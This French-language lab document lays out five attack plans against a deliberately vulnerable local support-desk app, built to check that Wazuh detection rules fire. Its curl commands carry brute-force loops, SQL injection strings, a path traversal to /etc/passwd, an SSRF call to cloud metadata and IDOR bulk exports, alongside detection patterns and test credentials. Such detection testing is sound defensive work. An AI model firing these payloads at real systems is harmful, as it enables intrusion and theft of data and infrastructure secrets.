# Attack Plans — SentinelX / SupportDesk

Ce document décrit les **plans d'attaque** exécutés contre l'application SupportDesk
pour valider la chaîne de détection Wazuh. Chaque plan est reproductible et correspond
à une (ou plusieurs) règle(s) de détection définie(s) dans
[`local_rules.xml`](../wazuh-docker/single-node/config/wazuh_cluster/local_rules.xml).

Les commandes sont regroupées dans le script
[`attacks/run-attacks.sh`](../attacks/run-attacks.sh), rejouable d'un seul coup.

---

## 1. Règles d'engagement (Rules of Engagement)

Ces règles s'appliquent à **tous** les plans ci-dessous.

- **Cible unique et autorisée** : l'instance locale `http://localhost:3000`, montée dans
  le laboratoire dockerisé du projet. Aucune autre machine, aucun service tiers, aucune
  cible externe ne doit être attaquée.
- **Environnement de laboratoire** : l'application est volontairement vulnérable ; les
  données (tickets, utilisateurs) sont des données de test issues du *seed* et ne
  contiennent aucune information réelle ou personnelle.
- **Attaques non destructives** : les scénarios génèrent du trafic malveillant mais ne
  détruisent pas de données et ne cherchent pas à mettre le service hors ligne. Aucun
  déni de service.
- **Objectif défensif** : le but n'est **pas** de compromettre l'application mais de
  prouver que chaque attaque laisse une trace exploitable et qu'elle est **détectée**
  par Wazuh.
- **Traçabilité** : chaque attaque est horodatée et émet un `request_id` unique
  (en-tête `X-Request-Id`), ce qui permet de relier une alerte à la requête d'origine.

## 2. Périmètre et environnement

| Élément | Valeur |
|---|---|
| Cible | `http://localhost:3000` (SupportDesk) |
| Détection | Wazuh 4.9.2 (single-node Docker) |
| Journal source | `logs/app.log` (une ligne = un événement JSON, voir `CONTRACT.md`) |
| Fichier de règles | `wazuh-docker/single-node/config/wazuh_cluster/local_rules.xml` |
| Visualisation | Dashboard Wazuh — filtre `rule.id:1001*` |

## 3. Outils

- **`curl`** : émission des requêtes HTTP (méthode, en-têtes, corps).
- **En-tête `X-Forwarded-For`** : l'application lit l'IP source depuis cet en-tête
  (voir `CONTRACT.md` §4). On l'utilise pour simuler des IP d'attaquant distinctes et
  pour que les règles de **corrélation** regroupent bien les événements par source.
- **Comptes de test** (issus du *seed*) :

  | Rôle | Email | Mot de passe |
  |---|---|---|
  | Utilisateur | `jdupont@supportdesk.local` | `User_123` |
  | Administrateur | `admin@supportdesk.local` | `Admin_123` |

## 4. Tableau de synthèse

| # | Plan | Endpoint | Auth | Règle(s) | Niveau | MITRE |
|---|---|---|---|---|---|---|
| 1 | Brute force | `POST /login` | — | 100101 → **100102** | 10 | T1110.001 |
| 2 | Injection SQL | `POST /tickets/search` | user | 100103 (+ **100109**) | 10 / 12 | T1190 |
| 3 | Path traversal | `GET /kb/view` | user | 100104 | 10 | T1083 |
| 4 | SSRF | `POST /admin/fetch` | admin | 100105 | 12 | T1190 |
| 5 | Exfiltration / IDOR | `GET /tickets/:id/export` | user | 100106 → **100107** | 10 | T1213 |

---

## Plan d'attaque N°1 — Brute force sur l'authentification

- **Objectif** : prouver qu'une succession rapide d'échecs de connexion depuis une même
  source est détectée comme une attaque par force brute.
- **MITRE ATT&CK** : `T1110.001` — Brute Force : Password Guessing (tactique *Credential Access*).
- **Règles Wazuh** : `100101` (échec unique, niveau 5) puis corrélation `100102`
  (niveau 10, **5 échecs en 60 s depuis la même `source_ip`**).
- **Pré-requis** : aucun (l'endpoint `/login` est public).

**Procédure** — 6 tentatives de connexion avec un mauvais mot de passe, depuis la même IP :

```bash
for i in $(seq 1 6); do
  curl -s -o /dev/null -X POST http://localhost:3000/login \
    -H "X-Forwarded-For: 198.51.100.7" \
    --data "email=admin@supportdesk.local&password=wrong$i"
done
```

**Trace attendue** (une ligne par tentative) :

```json
{"event_type":"auth_failure","source_ip":"198.51.100.7","user":"admin@supportdesk.local","method":"POST","endpoint":"/login","status_code":401, ...}
```

- **Détection attendue** : chaque échec déclenche `100101` ; au 5ᵉ échec en moins de
  60 s, la règle de corrélation `100102` se déclenche (niveau 10).
- **Critère de succès** : une alerte `rule.id:100102` apparaît dans le dashboard, avec
  `source_ip = 198.51.100.7`.
- **Remédiation (hors périmètre)** : limitation du nombre de tentatives (rate limiting /
  lockout), délai progressif, MFA.

---

## Plan d'attaque N°2 — Injection SQL

- **Objectif** : prouver qu'une charge d'injection SQL passée dans la recherche de
  tickets est détectée, y compris quand elle provoque une erreur serveur.
- **MITRE ATT&CK** : `T1190` — Exploit Public-Facing Application (tactique *Initial Access*).
- **Règles Wazuh** :
  - `100103` (niveau 10) — motif SQL (`UNION`, `OR '1'='1`, `--`, `;`, `OR 1=1`) dans le
    champ `body` d'un `ticket_search`.
  - `100109` (niveau 12) — si l'injection casse la requête SQL, l'application renvoie un
    `server_error` (500) : variante « injection à impact ».
- **Pré-requis** : une session utilisateur authentifiée (`/tickets/search` est protégé).

**Procédure** — se connecter, puis envoyer la charge dans le champ `search` :

```bash
# Ouverture de session (cookie)
curl -s -o /dev/null -c cookies.txt -X POST http://localhost:3000/login \
  --data "email=jdupont@supportdesk.local&password=User_123"

# a) Injection "toujours vrai" (contournement du filtre) -> 100103
curl -s -o /dev/null -b cookies.txt -X POST http://localhost:3000/tickets/search \
  -H "X-Forwarded-For: 203.0.113.66" \
  --data "search=x' OR '1'='1"

# b) Injection UNION mal formée (casse la requête -> 500) -> 100109
curl -s -o /dev/null -b cookies.txt -X POST http://localhost:3000/tickets/search \
  -H "X-Forwarded-For: 203.0.113.66" \
  --data "search=x' UNION SELECT 1,2,3,4,5,6,7,8,9--"
```

**Trace attendue (a)** :

```json
{"event_type":"ticket_search","source_ip":"203.0.113.66","method":"POST","endpoint":"/tickets/search","body":"search=x' OR '1'='1","status_code":200, ...}
```

- **Détection attendue** : (a) déclenche `100103` ; (b) déclenche `100109` (le code 500
  fait basculer l'`event_type` en `server_error`).
- **Critère de succès** : alertes `rule.id:100103` et `rule.id:100109` visibles, avec la
  charge SQL lisible dans `data.body`.
- **Remédiation (hors périmètre)** : requêtes paramétrées (*prepared statements*),
  validation/échappement des entrées, principe du moindre privilège sur la base.

---

## Plan d'attaque N°3 — Path traversal

- **Objectif** : prouver qu'une tentative de lecture de fichier hors du dossier autorisé
  (via la lecture d'un document de la base de connaissances) est détectée.
- **MITRE ATT&CK** : `T1083` — File and Directory Discovery.
- **Règle Wazuh** : `100104` (niveau 10) — motif de traversée (`../`, `%2e`, `%2f`,
  `%252`) dans le champ `query` d'un `kb_view`.
- **Pré-requis** : une session utilisateur authentifiée (`/kb/view` est protégé).

**Procédure** — demander un document avec une séquence de remontée de répertoire :

```bash
curl -s -o /dev/null -b cookies.txt \
  -H "X-Forwarded-For: 203.0.113.70" \
  "http://localhost:3000/kb/view?doc=../../../../../../etc/passwd"
```

**Trace attendue** :

```json
{"event_type":"kb_view","source_ip":"203.0.113.70","method":"GET","endpoint":"/kb/view","query":"doc=../../../../../../etc/passwd", ...}
```

- **Détection attendue** : la règle `100104` se déclenche (niveau 10). La variante
  encodée (`%2e%2e%2f`) est également couverte par le motif.
- **Critère de succès** : alerte `rule.id:100104` visible, avec la séquence de traversée
  lisible dans `data.query`.
- **Remédiation (hors périmètre)** : normaliser le chemin et vérifier qu'il reste dans le
  dossier autorisé (*allow-list* de documents), refuser `..`.

---

## Plan d'attaque N°4 — SSRF (Server-Side Request Forgery)

- **Objectif** : prouver qu'un abus de la fonction « aller chercher une URL côté serveur »
  pour viser une adresse interne est détecté.
- **MITRE ATT&CK** : `T1190` — Exploit Public-Facing Application.
- **Règle Wazuh** : `100105` (niveau 12) — adresse interne (`127.0.0.1`, `localhost`,
  `169.254.169.254`, `host.docker.internal`) dans le champ `body` d'un `admin_fetch`.
- **Pré-requis** : une session **administrateur** (`/admin/fetch` exige le rôle admin).

**Procédure** — se connecter en admin, puis demander au serveur de joindre l'endpoint de
métadonnées cloud (cas d'école du SSRF) :

```bash
# Session admin
curl -s -o /dev/null -c admin.txt -X POST http://localhost:3000/login \
  --data "email=admin@supportdesk.local&password=Admin_123"

# SSRF vers les métadonnées cloud
curl -s -o /dev/null -b admin.txt -X POST http://localhost:3000/admin/fetch \
  -H "X-Forwarded-For: 203.0.113.90" \
  --data "url=http://169.254.169.254/latest/meta-data/"
```

**Trace attendue** :

```json
{"event_type":"admin_fetch","source_ip":"203.0.113.90","method":"POST","endpoint":"/admin/fetch","body":"url=http://169.254.169.254/latest/meta-data/", ...}
```

- **Détection attendue** : la règle `100105` se déclenche (niveau 12 — critique, car un
  SSRF vers l'IP de métadonnées peut exposer des secrets d'infrastructure).
- **Critère de succès** : alerte `rule.id:100105` visible, avec l'URL interne lisible
  dans `data.body`.
- **Remédiation (hors périmètre)** : *allow-list* d'URL/domaines autorisés, blocage des
  IP internes et de lien-local (`169.254.0.0/16`, `127.0.0.0/8`), pas de suivi de
  redirections.

---

## Plan d'attaque N°5 — Exfiltration massive / IDOR

- **Objectif** : prouver qu'un utilisateur qui exporte en série des tickets ne lui
  appartenant pas (référence directe d'objet non contrôlée) est détecté comme une
  exfiltration de données.
- **MITRE ATT&CK** : `T1213` — Data from Information Repositories (tactique *Collection*).
- **Règles Wazuh** : `100106` (export unitaire, niveau 5) puis corrélation `100107`
  (niveau 10, **6 exports en 60 s depuis la même `source_ip`**).
- **Pré-requis** : une session utilisateur authentifiée. L'endpoint `/tickets/:id/export`
  ne vérifie pas la propriété du ticket (IDOR) : n'importe quel `id` est exportable.

**Procédure** — exporter en boucle plusieurs tickets de propriétaires différents :

```bash
for id in $(seq 1 8); do
  curl -s -o /dev/null -b cookies.txt \
    -H "X-Forwarded-For: 203.0.113.80" \
    "http://localhost:3000/tickets/$id/export"
done
```

**Trace attendue** (le log enrichit `ticket_id` et `ticket_owner`) :

```json
{"event_type":"ticket_export","source_ip":"203.0.113.80","user":"jdupont","endpoint":"/tickets/3/export","ticket_id":3,"ticket_owner":"mmartin","status_code":200, ...}
```

- **Détection attendue** : chaque export déclenche `100106` ; au 6ᵉ export en moins de
  60 s depuis la même source, la corrélation `100107` se déclenche. Le champ
  `ticket_owner` ≠ `user` met en évidence l'accès à des données d'autrui.
- **Critère de succès** : alerte `rule.id:100107` visible, regroupant les exports d'une
  même `source_ip`.
- **Remédiation (hors périmètre)** : contrôle d'autorisation côté serveur (vérifier que
  le ticket appartient à l'utilisateur ou qu'il est admin), quotas d'export, journalisation
  d'audit.

---

## 5. Rejeu complet

Les cinq plans s'exécutent en une seule commande :

```bash
bash attacks/run-attacks.sh
```

Puis dans le dashboard Wazuh, filtre `rule.id:1001*` (période *Last 15 minutes*) pour
voir l'ensemble des alertes générées, par niveau, source et technique MITRE.
